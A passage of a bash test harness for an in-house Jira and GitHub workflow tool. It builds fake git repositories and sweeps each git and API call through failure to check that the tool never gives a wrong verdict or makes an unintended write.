  sed -i.bak "/^$1=/d" "$MAIN/.jst/jira-sdlc-tools.local.env"; printf '%s=%s\n' "$1" "$2" >> "$MAIN/.jst/jira-sdlc-tools.local.env"; }

# push_change <repo> <branch> <file> <text> [<from>] — a commit on origin's <branch> (cut from <from> when new).
push_change() {
  local d="$LAB/scratch"; rm -rf "$d"
  git clone -q "$R/$1.git" "$d"
  if git -C "$d" rev-parse -q --verify "origin/$2" >/dev/null; then git -C "$d" checkout -q -B "$2" "origin/$2"
  else git -C "$d" checkout -q -b "$2" "origin/${5:-development}"; fi
  mkdir -p "$d/$(dirname "$3")"; printf '%s\n' "$4" > "$d/$3"; git -C "$d" add -A; git -C "$d" commit -qm "$2: $3"
  git -C "$d" push -q origin "$2"; git -C "$d" rev-parse HEAD; rm -rf "$d"
}
# resolve_merge <repo> <branch> <from> <file> <text> — merge origin/<from> into <branch>, the conflict resolved.
resolve_merge() {
  local d="$LAB/scratch"; rm -rf "$d"
  git clone -q "$R/$1.git" "$d"; git -C "$d" checkout -q -B "$2" "origin/$2"
  git -C "$d" merge -q --no-edit "origin/$3" >/dev/null 2>&1
  printf '%s\n' "$5" > "$d/$4"; git -C "$d" add -A; git -C "$d" commit -qm "merge $3 into $2" >/dev/null 2>&1
  git -C "$d" push -q origin "$2"; rm -rf "$d"
}
# pointer <branch> <member> <sha> — the root's <branch> records <member> at <sha> (a landing commit).
pointer() {
  local d="$LAB/scratch"; rm -rf "$d"
  git clone -q "$R/parent.git" "$d"
  if git -C "$d" rev-parse -q --verify "origin/$1" >/dev/null; then
    git -C "$d" checkout -q -B "$1" "origin/$1"
    # Bring the base in first, as repos.sh land does: its pointers may have moved since (a gitlink conflict,
    # settled by the pointer set below).
    [ -z "${4:-}" ] || git -C "$d" merge -q --no-edit "origin/$4" >/dev/null 2>&1
  else git -C "$d" checkout -q -b "$1" "origin/${4:-development}"; fi
  git -C "$d" update-index --cacheinfo "160000,$3,$2"; git -C "$d" commit -qm "land $2" >/dev/null; git -C "$d" push -q origin "$1"; rm -rf "$d"
}
tip() { git --git-dir "$R/$1.git" rev-parse "refs/heads/$2"; }
# land_merge <KEY> — the lander (repos.sh land, JSW-88), then its landing PR merged, as the merge decision would.
land_merge() { local o; o=$(rpo "$MAIN" land "$1" --role reviewer); ctl merge acme/parent "$(field "$o" pr | sed 's#.*/##')" >/dev/null; }
reads() { : > "$FAKE_STATE/calls.log"; }   # reads; …; count <pattern> — the calls since
count() { grep -c -- "$1" "$FAKE_STATE/calls.log" 2>/dev/null || true; }

rp()  { (cd "$1" && shift && bash "$P/repos.sh" "$@"; echo "exit=$?") 2>&1; }       # stdout+stderr, exit=
rpo() { (cd "$1" && shift && bash "$P/repos.sh" "$@") 2>/dev/null; }                # stdout only
rpc() { (cd "$1" && shift && bash "$P/repos.sh" "$@"); }                             # as contract_run runs it
ur()  { (cd "$1" && shift && bash "$P/user.sh" "$@"; echo "exit=$?") 2>&1; }         # user.sh (JSW-91): stdout+stderr, exit=
# rq/rqo — the user's repos.sh verbs (record qa override, dismiss, fixes, release-hold) as user.sh runs them: JSW_USER_SH
# set and JSW_RUN unset (user.sh refuses inside an app run, so it never hands one on), whatever the caller exported (the
# qa, findings and fixes sweeps export the reviewer's run for their record verbs). Section 14's cases prove the refusals.
rq()  { (cd "$1" && shift && env -u JSW_RUN JSW_USER_SH=1 bash "$P/repos.sh" "$@"; echo "exit=$?") 2>&1; }
rqo() { (cd "$1" && shift && env -u JSW_RUN JSW_USER_SH=1 bash "$P/repos.sh" "$@") 2>/dev/null; }
field() { printf '%s\n' "$1" | sed -n "s/^$2=//p" | head -1; }
# git diff and diff-tree honour submodule.<name>.ignore (the root's config, or its .gitmodules), and git diff
# diff.ignoreSubmodules: with `all`, a gitlink's change drops out of their output (JSW-104; diff-tree in rv_check, JSW-89
# revision 4). No such setting may change a verdict.
# ignoring <how> <cmd…> — <cmd> with the root's git told to hide the members' pointer moves: `module`
# submodule.<m>.ignore=all in .git/config, `gitmodules` the same in .gitmodules, `diff` diff.ignoreSubmodules=all.
ignoring() { local how="$1" m rc; shift
  for m in ${IGNORE_MEMBERS:-app server}; do case "$how" in
    module)     git -C "$MAIN" config "submodule.$m.ignore" all ;;
    gitmodules) git -C "$MAIN" config -f "$MAIN/.gitmodules" "submodule.$m.ignore" all ;;
    diff)       git -C "$MAIN" config diff.ignoreSubmodules all ;;
  esac; done
  "$@"; rc=$?
  for m in app server; do git -C "$MAIN" config --unset "submodule.$m.ignore" 2>/dev/null; done
  git -C "$MAIN" config --unset diff.ignoreSubmodules 2>/dev/null; git -C "$MAIN" checkout -q -- .gitmodules
  return "$rc"; }
HIDES="module gitmodules diff"
# relander <branch> <subject> <member> <keep: ours|theirs|containing|sha> — a two-parent commit on origin's <branch>: the
# base (development) merged in, the tree git's merge with <member>'s pointer set as asked. `containing` is what the
# lander itself writes (the pointer that contains both sides); `ours` keeps the branch's pointer (a rollback).
relander() {
  local d="$LAB/rl" p1 p2 a b keep; rm -rf "$d"; git clone -q "$R/parent.git" "$d"; git -C "$d" checkout -q -B t "origin/$1"
  p1=$(git -C "$d" rev-parse HEAD); p2=$(git -C "$d" rev-parse origin/development)
  git -C "$d" read-tree "$(git -C "$d" merge-tree --write-tree --no-messages "$p1" "$p2" | head -1)"
  a=$(git -C "$d" rev-parse "$p1:$3"); b=$(git -C "$d" rev-parse "$p2:$3")
  case "$4" in ours) keep=$a ;; theirs) keep=$b ;;
    containing) if git --git-dir "$R/$3.git" merge-base --is-ancestor "$a" "$b"; then keep=$b; else keep=$a; fi ;;
    *) keep=$4 ;; esac   # a sha: the pointer the lander sets (its PR's merge commit)
  git -C "$d" update-index --cacheinfo "160000,$keep,$3"
  c=$(git -C "$d" commit-tree "$(git -C "$d" write-tree)" -p "$p1" -p "$p2" -m "$2")
  git -C "$d" push -q -f origin "$c:refs/heads/$1"; echo "$c"; rm -rf "$d"; }

# --- story QA's worlds (JSW-90, section 13 and the qa, findings and fixes sweeps) ------------------------------------
QSB=feature/XX-60-the-qa-story
# qsetenv <KEY> <value> — setenv, in the story's worktree's local env too (each checkout has its own copy)
qsetenv() { setenv "$1" "$2"; [ ! -f "${QWT:-/nonexistent}/.jst/jira-sdlc-tools.local.env" ] || {
  sed -i.bak "/^$1=/d" "$QWT/.jst/jira-sdlc-tools.local.env"; printf '%s=%s\n' "$1" "$2" >> "$QWT/.jst/jira-sdlc-tools.local.env"; }; }
# qa_world <world> [<member>] — XX-60 with XX-61 and XX-62 merged into its branch, each with its QA plan (XX-61's in the
# member when there is one), the story current: advance has cut its worktree for QA (QWT).
qa_world() {
  local m="${2:-}" r
  mkworld "$1" ${m:+"$m"}
  ctl issue XX-60 Story "The QA story"; ctl issue XX-61 Subtask "The first" XX-60; ctl issue XX-62 Subtask "The second" XX-60
  [ -z "$m" ] || rp "$MAIN" cut XX-60 --role assigner --add "$m" >/dev/null
  rp "$MAIN" advance XX-60 --role assigner >/dev/null
  r=${m:-parent}
  push_change "$r" feature/XX-61-the-first docs/qa/XX-61.md "plan 61" >/dev/null
  ctl pr "acme/$r" 61 feature/XX-61-the-first "$QSB"; ctl merge "acme/$r" 61 >/dev/null
  [ -z "$m" ] || land_merge XX-61
  push_change parent feature/XX-62-the-second docs/qa/XX-62.md "plan 62" >/dev/null
  ctl pr acme/parent 62 feature/XX-62-the-second "$QSB"; ctl merge acme/parent 62 >/dev/null
  rp "$MAIN" advance XX-60 --role assigner >/dev/null
  QWT="$WT/worktree-XX-60"; cp "$MAIN/.jst/jira-sdlc-tools.local.env" "$QWT/.jst/" 2>/dev/null
}

# --- 9. the failure sweep (JSW-89, the JSW-104 rule: a failed read is unknown, never an answer; unknown never writes) --
# Each scenario's world is built once and kept. The command runs once healthy (its answer; a writing command runs
# again, and the world after both is the healthy one), counting its git calls (the fake git's FAKE_GIT_NTH, JSW-104's)
# and its GitHub and Jira calls (the fakes' FAKE_API_NTH). Then each of those calls fails in turn, on the kept world:
#   - a read-only command (next, story) answers as healthy, or unknown: never another verdict;
#   - a writing command (refresh, land, advance) answers as healthy, or unknown, pending or refused: never another
#     success or verdict; and the world it leaves, run again with nothing failing, is the healthy one: a failed call
#     never pushes, creates or posts what a healthy run wouldn't (an unrecorded tip merged, an empty merge, a second
#     sub-task, a verdict lost, a landing without R5).
# The world is restored only when a failed run changed it, and run again only then. Run it with --sweep [<scenario>…]:
# it takes minutes per scenario, so it is CI's own job (validator.yml, machine-sweep), never the default run.
sw_state() {   # sw_state — what a run may write: branches and records on every remote, worktrees, PRs, statuses, issues
  local r ref
  for r in "$R"/*.git; do
    git --git-dir "$r" for-each-ref --format="$(basename "$r" .git) %(refname) %(objectname)" refs/heads
    # the machine's record of its creates: the keys it meant to create (the issues themselves are Jira's, below; a result
    # line that couldn't be pushed is only a faster read later, never a second issue)
    for ref in $(git --git-dir "$r" for-each-ref --format='%(refname)' refs/jsw/created); do
      git --git-dir "$r" log -1 --format=%B "$ref" | sed -n "s#^creating=\([^ ]*\).*#$ref \1#p" | sort -u
    done
    # story QA's (JSW-90): the record of its rounds, and a hold on the landing lock (JST_STORY_QA_ON_REFRESH=hold)
    for ref in $(git --git-dir "$r" for-each-ref --format='%(refname)' refs/jsw/qa); do
      git --git-dir "$r" log -1 --format=%B "$ref" | grep -E '^(result|round|again)=' | sed "s#^#$ref #" | sort
    done
    git --git-dir "$r" log -1 --format=%B refs/jsw/lock/landing 2>/dev/null | sed -n 's/^hold=/hold /p'
  done
  git -C "$MAIN" worktree list --porcelain | grep -E '^(worktree|branch) ' | sort
  python3 - "$FAKE_STATE" <<'PY'
import json, os, sys
gh = json.load(open(os.path.join(sys.argv[1], "gh.json")))
for slug, repo in sorted(gh["repos"].items()):
    for p in sorted(repo["prs"], key=lambda p: p["number"]):
        print("pr", slug, p["number"], p["state"], p["head"], p["base"], p.get("merge_oid", ""))
newest = {}
for sha, rows in gh["statuses"].items():
    for r in rows:
        newest[(sha, r["context"])] = (r["state"], r["description"])
for k in sorted(newest):
    print("status", k[0], k[1], *newest[k])
jira = json.load(open(os.path.join(sys.argv[1], "jira.json")))
for k, i in sorted(jira["issues"].items()):
    print("issue", k, i["summary"], i.get("parent"), i.get("status"), ",".join(i.get("blocked_by", [])), i.get("assignee"))
for k, cs in sorted(jira.get("comments", {}).items()):   # the story's findings, dismissals and the rest (JSW-90)
    for c in cs:
        print("comment", k, c["text"].split("\n")[0])
PY
}
sw_restore() { rm -rf "$W"; cp -a "$W.sweep" "$W"; }
# sw_run <git|api|none> <n> <repos.sh args…> — the command with its nth git (or API) call failing; output in SW_OUT.
SW_OUT="" SW_NAME=""
sw_run() {
  local mode="$1" i="$2" d="$LAB/sweepcalls"; shift 2
  rm -rf "$d"; mkdir -p "$d"
  case "$mode" in
    git)  SW_OUT=$(export FAKE_GIT_DIR="$d" FAKE_GIT_NTH="$i"; unset FAKE_API_NTH; ${SW_RP:-rp} "${SW_DIR:-$MAIN}" "$@") ;;
    api)  SW_OUT=$(export FAKE_GIT_DIR="$d" FAKE_API_NTH="$i"; unset FAKE_GIT_NTH; ${SW_RP:-rp} "${SW_DIR:-$MAIN}" "$@") ;;
    *)    SW_OUT=$(export FAKE_GIT_DIR="$d" FAKE_GIT_NTH=0 FAKE_API_NTH=0; ${SW_RP:-rp} "${SW_DIR:-$MAIN}" "$@") ;;
  esac
}
# sw_known <sweep> <failed call> — a known gap outside this issue: the sweep says it on every run and doesn't fail on it.
# Each names who owns it; take it out when that lands.
sw_known() {
  case "$1:$2" in
    land*:*"context=jsw/land"*|hold-end:*"context=jsw/land"*|user-merge:*"context=jsw/land"*|user-land:*"context=jsw/land"*)
      echo "a jsw/land GitHub refuses leaves a lander commit without it, by design (JSW-88: land --check proves the commit by the rule)" ;;
    user-land:*"push -q --force-with-lease=refs/jsw/lock/landing:"*" origin :refs/jsw/lock/landing"*)
      echo "the landed story's hold whose release push failed stays its landing's lock until JST_LOCK_TTL, by design (JSW-113); then the next landing finds the story merged and ends it (item 254)" ;;
    cut:*"/app push -q -u origin feature/XX-62-the-second"*)
      echo "provision --add whose member push failed leaves the member's local branch unpushed, and its re-run can't create it again (switch -c): found by this sweep (JSW-93, its report's Found outside), provision's to fix" ;;
    *) return 1 ;;
  esac
}
# sw_bad <line> — a violation found: said as known when sw_known names it (checked first, so a known call is never
# skipped: only what it gets wrong is excused), else added to the sweep's failures.
sw_bad() {
  local k
  if k=$(sw_known "$SW_NAME" "$what"); then printf '  known %s: %s\n' "$k" "$(printf '%s' "$1" | cut -c1-160)"
  else bad="$bad
$1"; fi
}
# sweep <label> <read|write> <field> <repos.sh args…> — the sweep of one command on the world in use (above).
sweep() {
  local label="$1" kind="$2" fld="$3" d="$LAB/sweepcalls" ng na want whole got out how mode i n bad="" hit=0 pristine cur healthy what r l known
  shift 3
  sw_on "$SW_NAME" || return 0   # not asked for: never run (and never reached) under another name's job
  REACHED="$REACHED$SW_NAME: $label
"
  rm -rf "$W.sweep"; cp -a "$W" "$W.sweep"
  pristine=$(sw_state)
  sw_run none 0 "$@"
  # The healthy run's counts: no call at all (git or GitHub/Jira) is a world that broke before the command ran, and a
  # counter holding no number didn't record; either sweeps nothing, so it fails, never passes (JSW-112).
  ng=$(sw_count "$d/n") || bad="$bad
the git call counter recorded no number"
  na=$(sw_count "$d/api-n") || bad="$bad
the GitHub/Jira call counter recorded no number"
  [ "$ng" -gt 0 ] || [ "$na" -gt 0 ] || bad="$bad
the healthy run counted no git and no GitHub/Jira call"
  want=$(field "$SW_OUT" "$fld"); whole=$SW_OUT
  [ "$kind" = read ] || ${SW_RP:-rp} "${SW_DIR:-$MAIN}" "$@" >/dev/null
  healthy=$(sw_state)
  [ "$healthy" != "$pristine" ] || [ "$kind" = read ] || no "sweep: $label: the healthy run wrote nothing (a scenario that tests nothing)"
  sw_restore
  # No git config hides a pointer move from a verdict (JSW-104; rv_check, JSW-89 revision 4): with members, the healthy
  # run again with the root's git told to hide their moves each way (ignoring) gives the same answer (a read command's
  # whole output) and reaches the same world. Once per sweep, not per shard.
  if [ -f "$MAIN/.gitmodules" ] && { [ -z "${SWEEP_SHARD:-}" ] || [ "${SWEEP_SHARD%/*}" = 0 ]; }; then
    for how in $HIDES; do
      out=$(ignoring "$how" ${SW_RP:-rp} "${SW_DIR:-$MAIN}" "$@"); got=$(field "$out" "$fld")
      if [ "$kind" = read ] && [ "$out" != "$whole" ]; then bad="$bad
$how hiding pointer moves → another answer: $(diff <(printf '%s\n' "$whole") <(printf '%s\n' "$out") | grep '^[<>]' | head -2 | paste -sd' ' -)"
      elif [ "$got" != "$want" ]; then bad="$bad
$how hiding pointer moves → $fld=$got (healthy: $want)"; fi
      if [ "$kind" = write ]; then
        ignoring "$how" ${SW_RP:-rp} "${SW_DIR:-$MAIN}" "$@" >/dev/null; cur=$(sw_state)
        [ "$cur" = "$healthy" ] || bad="$bad
$how hiding pointer moves → a world no healthy run reaches: $(diff <(printf '%s\n' "$healthy") <(printf '%s\n' "$cur") | grep '^[<>]' | head -3 | paste -sd' ' -)"
        sw_restore
      fi
    done
  fi
  for mode in git api; do
    n=$ng; [ "$mode" = api ] && n=$na
    i=1
    while [ "$i" -le "$n" ]; do
      # SWEEP_SHARD=<k>/<n>: only the calls whose number is k modulo n (CI splits the long sweeps across jobs)
      if [ -n "${SWEEP_SHARD:-}" ] && [ $(( i % ${SWEEP_SHARD#*/} )) -ne "${SWEEP_SHARD%/*}" ]; then i=$((i + 1)); continue; fi
      sw_run "$mode" "$i" "$@"
      what=$(cat "$d/failed" "$d/api-failed" 2>/dev/null | head -1 | cut -c1-160)
      if [ -n "$what" ]; then
        hit=$((hit + 1)); got=$(field "$SW_OUT" "$fld")
        # no answer at all (an error, exit non-zero: nothing to read, a refusal to run) is no verdict either
        [ -n "$got" ] || [ "$(field "$SW_OUT" exit)" = 0 ] || got=unknown
        case "$kind:$got" in
          read:"$want"|read:unknown) ;;
          read:*) sw_bad "$mode $what → $fld=${got:-none} (healthy: $want)" ;;
          write:"$want"|write:unknown|write:pending|write:refused|write:) ;;
          write:*) sw_bad "$mode $what → $fld=$got (healthy: $want)" ;;
        esac
        if [ "$kind" = write ]; then
          # A lock whose release failed is left until it goes stale (JST_LOCK_TTL), by design: it expires here at once. A
          # hold (JST_STORY_QA_ON_REFRESH=hold) is no released lock: it stays, and is part of the world (sw_state).
          for r in "$R"/*.git; do git --git-dir "$r" for-each-ref --format='%(refname)' refs/jsw/lock | while read -r l; do
            git --git-dir "$r" log -1 --format=%B "$l" | grep -q '^hold=' || git --git-dir "$r" update-ref -d "$l"; done; done
          cur=$(sw_state)
          # A result (land's, refresh's: what the run did, not a state read after it) is a success only with the healthy
          # run's writes behind it: a failed call that answers it and wrote nothing claims what didn't happen (JSW-105: a
          # failed commit-tree answered result=landed).
          if [ "$fld" = result ] && [ "$cur" = "$pristine" ] && [ "$healthy" != "$pristine" ] && [ "$got" = "$want" ]; then
            sw_bad "$mode $what → $fld=$got, but it wrote nothing (the healthy run's $fld writes)"
          fi
          if [ "$cur" != "$pristine" ]; then   # it wrote: the next healthy run must finish exactly the healthy result
            ${SW_RP:-rp} "${SW_DIR:-$MAIN}" "$@" >/dev/null; cur=$(sw_state)
            [ "$cur" = "$healthy" ] || { ${SW_RP:-rp} "${SW_DIR:-$MAIN}" "$@" >/dev/null; cur=$(sw_state); }
            [ "$cur" = "$healthy" ] || sw_bad "$mode $what → a world no healthy run reaches: $(diff <(printf '%s\n' "$healthy") <(printf '%s\n' "$cur") | grep '^[<>]' | head -3 | paste -sd' ' -)"
            sw_restore
          fi
        fi
      fi
      i=$((i + 1))
    done
  done
  sw_restore; rm -rf "$W.sweep"
  is "sweep: $label${SWEEP_SHARD:+ (shard $SWEEP_SHARD)}: $ng git and $na GitHub/Jira calls, each failing in turn ($hit runs): never another answer, never a write no healthy run makes" "$bad" ""
}
# The scenarios. Each builds its world (mkworld), then sweeps its commands.
# sw_on <name…> — any of these sweeps asked for (every one with no names: --sweep alone); a name not in SWEEP_NAMES fails
sw_on() { local x
  for x; do case " $SWEEP_NAMES " in *" $x "*) ;; *) no "sweep: sw_on: no sweep named '$x' (one of: $SWEEP_NAMES)" ;; esac; done
  [ -n "$SWEEP_ONLY" ] || return 0; for x; do case " $SWEEP_ONLY " in *" $x "*) return 0 ;; esac; done; return 1; }
REACHED=""   # the section 9 sweep lines this run reached, `<name>: <label>` (one line per sweep)
sw_okd() { ctl status "$1" jsw/review success "v1 approved · reviewer · run app:1"; }
sw_story() {   # sw_story <world> <members…> — XX-40 with XX-41 (app work) merged and landed; XX-43 approved, open
  local w="$1"; shift
  mkworld "$w" "$@"
  ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; ctl issue XX-43 Subtask "The third" XX-40
  rp "$MAIN" cut XX-40 --role assigner --add "$*" >/dev/null; rp "$MAIN" advance XX-40 --role assigner >/dev/null
  push_change app feature/XX-43-the-third third.txt third >/dev/null; ctl pr acme/app 14 feature/XX-43-the-third feature/XX-40-the-story
  sw_okd "$(tip app feature/XX-43-the-third)"
  push_change app feature/XX-41-the-first first.txt first >/dev/null; ctl pr acme/app 12 feature/XX-41-the-first feature/XX-40-the-story
  sw_okd "$(tip app feature/XX-41-the-first)"; ctl merge acme/app 12 >/dev/null; land_merge XX-41; }
# landing_lock <field=value…> — the root's landing lock on origin, set by hand to these fields (a hold, a landing under it)
landing_lock() { local c
  c=$( { echo "jsw lock landing"; printf '%s\n' "$@"; } | git --git-dir "$R/parent.git" commit-tree "$(git --git-dir "$R/parent.git" mktree </dev/null)")
  git --git-dir "$R/parent.git" update-ref refs/jsw/lock/landing "$c"; }
# lk <MLOCK_HOLD_FOR> <lock.sh function> <args…> — the function called in the main checkout as repos.sh calls it (the
# locks on the root's origin, JST_LOCK_TTL and JST_QA_HOLD_TTL their defaults): rc=, err=, new= (MLOCK_HOLD_NEW).
lk() { local f="$1"; shift
  (cd "$MAIN" || exit 1; ROOT=$MAIN TMOUT_CMD="" ERRF="$LAB/lk-err"; cfg() { return 1; }
   . "$P/machine/lock.sh"; MLOCK_HOLD_FOR=$f
   "$@"; printf 'rc=%s\nerr=%s\nnew=%s\n' "$?" "$MLOCK_ERR" "$MLOCK_HOLD_NEW") 2>&1; }
# another_issue — XX-5, a top-level issue's app PR approved and merged into development: its landing is due
another_issue() {
  ctl issue XX-5 Task "The fix"; push_change app feature/XX-5-the-fix fix5.txt fix >/dev/null
  ctl pr acme/app 11 feature/XX-5-the-fix development; ctl status "$(tip app feature/XX-5-the-fix)" jsw/review success "v1 approved · reviewer · run app:1"
  ctl merge acme/app 11 >/dev/null; }
sweep_all() {
  if sw_on feature-next feature-refresh feature-advance; then   # a feature behind its story's branch (R2)
    sw_story swf app
    ! sw_on feature-next || SW_NAME=feature-next sweep "next on a feature (XX-43, approved, behind)" read state next XX-43 --role reviewer
    ! sw_on feature-refresh || SW_NAME=feature-refresh sweep "refresh on a feature (XX-43, members first)" write result refresh XX-43 --role executor
    ! sw_on feature-advance || SW_NAME=feature-advance sweep "advance on its story (R2: XX-43 refreshed)" write state advance XX-40 --role assigner
  fi
  if sw_on feature-next; then   # a single repo: a refresh feature, its conflict with development (vs_dev, JSW-89 r4)
    mkworld swx
    ctl issue XX-80 Story "Solo"; ctl issue XX-81 Subtask "Only piece" XX-80
    rp "$MAIN" advance XX-80 --role assigner >/dev/null
    push_change parent feature/XX-81-only-piece core/models.py story >/dev/null
    ctl pr acme/parent 81 feature/XX-81-only-piece feature/XX-80-solo; ctl merge acme/parent 81 >/dev/null
    push_change parent development core/models.py "dev again" >/dev/null
    rp "$MAIN" advance XX-80 --role assigner >/dev/null; rp "$MAIN" advance XX-80 --role assigner >/dev/null   # XX-82, cut
    SW_NAME=feature-next sweep "next on a refresh feature (XX-82, conflicts with development)" read state next XX-82 --role reviewer
  fi
  if sw_on story-next story-refresh; then   # every feature merged, development records app past the story (R4, the recipe)
    sw_story sws app; ctl merge acme/app 14 >/dev/null; land_merge XX-43
    pointer development app "$(push_change app development other.txt "another issue")"
    push_change parent development dev.txt "root work" >/dev/null
    ! sw_on story-next || SW_NAME=story-next sweep "next on a story (refresh, R4)" read state next XX-40 --role reviewer
    ! sw_on story-next || SW_NAME=story-next sweep "story on it" read state story XX-40 --role reviewer
    ! sw_on story-refresh || SW_NAME=story-refresh sweep "refresh on a story (members first, the pointer recipe)" write result refresh XX-40 --role executor
  fi
  if sw_on story-next; then   # a hand merge of development on the story's branch, app at a commit nobody reviewed (r4)
    sw_story swh app; ctl merge acme/app 14 >/dev/null; land_merge XX-43
    push_change parent development dev.txt "root work" >/dev/null
    relander feature/XX-40-the-story "Merge development into the story" app "$(push_change app side-unreviewed u.txt u)" >/dev/null
    SW_NAME=story-next sweep "next on a story (a hand merge pointing app at an unreviewed commit: foreign-commit)" read state next XX-40 --role reviewer
  fi
  if sw_on land; then      # the story's own PRs open, its member PR merged, development moved: land refreshes (R5)
    sw_story swl app; ctl merge acme/app 14 >/dev/null; land_merge XX-43
    for r in parent app; do ctl status "$(tip $r feature/XX-40-the-story)" jsw/qa success "v1 passed · round 1 · run app:2"; done
    ctl pr acme/app 20 feature/XX-40-the-story development; ctl pr acme/parent 30 feature/XX-40-the-story development
    for r in parent app; do sw_okd "$(tip $r feature/XX-40-the-story)"; done; ctl merge acme/app 20 >/dev/null
    push_change parent development notes.txt "root work" >/dev/null
    SW_NAME=land sweep "land with R5 (the story refreshed, then landed)" write result land XX-40 --role reviewer
  fi
  if sw_on land-reland; then   # two landings moving one pointer (P16): XX-12's landed past XX-11's open landing PR
    mkworld swr app            # XX-11 re-lands: land_build's two-parent path, the base merged in (JSW-105)
    for k in 11 12; do
      ctl issue "XX-$k" Task "Landing $k"; git --git-dir "$R/parent.git" branch "feature/XX-$k-landing-$k" development
      push_change app "feature/XX-$k-landing-$k" "XX-$k.txt" "XX-$k" >/dev/null
      ctl pr acme/app "6$k" "feature/XX-$k-landing-$k" development
      ctl status "$(tip app "feature/XX-$k-landing-$k")" jsw/review success "v1 approved · reviewer · run app:501"
    done
    ctl merge acme/app 611 >/dev/null; ctl merge acme/app 612 >/dev/null
    rp "$MAIN" land XX-11 --role reviewer >/dev/null; land_merge XX-12
    SW_NAME=land-reland sweep "land re-landing XX-11 (two parents: the base merged in, each pointer the commit containing both)" \
      write result land XX-11 --role reviewer
  fi
  if sw_on land-hold; then   # as land's, under JST_STORY_QA_ON_REFRESH=hold and JST_QA=required (JSW-90)
    sw_story swlh app; ctl merge acme/app 14 >/dev/null; land_merge XX-43; setenv JST_QA required; setenv JST_STORY_QA_ON_REFRESH hold
    for r in parent app; do ctl status "$(tip $r feature/XX-40-the-story)" jsw/qa success "v1 passed · round 1 · run app:2"; done
    ctl pr acme/app 20 feature/XX-40-the-story development; ctl pr acme/parent 30 feature/XX-40-the-story development
    for r in parent app; do sw_okd "$(tip $r feature/XX-40-the-story)"; done; ctl merge acme/app 20 >/dev/null
    push_change parent development notes.txt "root work" >/dev/null
    SW_NAME=land-hold sweep "land with R5 under JST_STORY_QA_ON_REFRESH=hold (refreshed, the landing lock held for the story)" write result land XX-40 --role reviewer
    rp "$MAIN" land XX-40 --role reviewer >/dev/null   # the hold taken (healthy)
    SW_RP=rq SW_NAME=land-hold sweep "release-hold (the user's: the hold released, the reason on the story)" write released release-hold XX-40 --reason "abandoned" --role reviewer
    # JSW-113: the hold expired, its story's own landing busy under it (the clock stopped: the refusal names the lock's age,
    # and a long sweep never reads it stale)
    another_issue; export FAKE_NOW; FAKE_NOW=$(date +%s)
    landing_lock "holder=XX-40's lander pid 9" "since=$FAKE_NOW" "hold=XX-40" "held=1"
    SW_NAME=land-hold sweep "land of another issue under an expired hold, its story's own landing busy (refused: the ordinary lock, JSW-113)" read result land XX-5 --role reviewer
    unset FAKE_NOW
    landing_lock "holder=XX-40's lander pid 9" "since=$(date +%s)" "hold=XX-40" "held=1"
    rq "$MAIN" release-hold XX-40 --reason "stopped" --role reviewer >/dev/null   # refused while that landing runs
    landing_lock "holder=XX-40's lander pid 9" "since=$(date +%s)" "hold=XX-40"     # the landing ended: the hold put back
    SW_RP=rq SW_NAME=land-hold sweep "release-hold after a refused one (the releasing line kept, the hold released, then the released line: JSW-113)" write released release-hold XX-40 --reason "stopped" --role reviewer
  fi
  if sw_on hold-end; then   # a root-only story under hold, merged by the app's landing queue (nothing of the plugin ran after)
    QWT=""; mkworld swhe app; ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40
    setenv JST_QA required; setenv JST_STORY_QA_ON_REFRESH hold; SBH=feature/XX-40-the-story
    rp "$MAIN" cut XX-40 --role assigner >/dev/null; rp "$MAIN" advance XX-40 --role assigner >/dev/null
    push_change parent feature/XX-41-the-first root.txt first >/dev/null
    ctl pr acme/parent 41 feature/XX-41-the-first "$SBH"; ctl merge acme/parent 41 >/dev/null
    ctl status "$(tip parent "$SBH")" jsw/qa success "v1 passed · round 1 · run app:2"
    ctl pr acme/parent 30 "$SBH" development; sw_okd "$(tip parent "$SBH")"
    push_change parent development notes.txt "root work" >/dev/null
    rp "$MAIN" land XX-40 --role reviewer >/dev/null; rp "$MAIN" advance XX-40 --role assigner >/dev/null
    (cd "$WT/worktree-XX-40" && cp "$MAIN/.jst/jira-sdlc-tools.local.env" .jst/ && JSW_RUN=652 bash "$P/repos.sh" record qa passed --role reviewer >/dev/null 2>&1)
    sw_okd "$(tip parent "$SBH")"; ctl merge acme/parent 30 >/dev/null; another_issue
    SW_NAME=hold-end sweep "land of another issue after the held root-only story merged with nothing run after it (the hold ends: item 254)" write result land XX-5 --role reviewer
  fi
  if sw_on advance-jira; then   # the Jira reconcile (JSW-91, D9): Jira behind what git and GitHub say
    mkworld swaj; ctl issue XX-7 Task "A single one"
    push_change parent feature/XX-7-a-single-one work.txt w >/dev/null; ctl pr acme/parent 31 feature/XX-7-a-single-one development
    SW_NAME=advance-jira sweep "advance's Jira reconcile (XX-7's PR open, Jira To Do: moved to In Review)" write state advance XX-7 --role executor
    ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "Bee" XX-40; ctl issue XX-42 Subtask "Sea" XX-40; ctl links XX-42 XX-41
    rp "$MAIN" advance XX-40 --role assigner >/dev/null; ctl jstatus XX-40 "To Do"; ctl jstatus XX-41 "To Do"   # the cuts, then Jira behind
    SW_NAME=advance-jira sweep "advance's Jira reconcile on a story (cut already, Jira still To Do: the story and its cut feature In Progress)" write state advance XX-40 --role assigner
  fi
  if sw_on cut; then   # repos.sh cut with members (JSW-93: check-repos.sh's cut sweep, moved here with cut onto the machine)
    mkworld swc app
    ctl issue XX-60 Story "The story"; ctl issue XX-61 Subtask "The first" XX-60; ctl issue XX-62 Subtask "The second" XX-60
    ctl links XX-62 XX-61
    rp "$MAIN" cut XX-60 --role assigner --add app >/dev/null; rp "$MAIN" cut XX-61 --role assigner >/dev/null
    push_change app feature/XX-61-the-first first.txt first >/dev/null; ctl pr acme/app 12 feature/XX-61-the-first feature/XX-60-the-story
    sw_okd "$(tip app feature/XX-61-the-first)"; ctl merge acme/app 12 >/dev/null; land_merge XX-61
    SW_NAME=cut sweep "cut with members, a merged feature (refused)" read cut cut XX-61 --role assigner
    SW_NAME=cut sweep "cut with members, a ready feature (its branch, its worktree, the story's members)" write cut cut XX-62 --role assigner
  fi
  if sw_on user-merge; then   # user.sh merge and relink (JSW-91, D7, D12)
    mkworld swum; ctl issue XX-5 Task "The fix"
    push_change parent feature/XX-5-the-fix fix.txt fix >/dev/null; ctl pr acme/parent 31 feature/XX-5-the-fix development
    sw_okd "$(tip parent feature/XX-5-the-fix)"
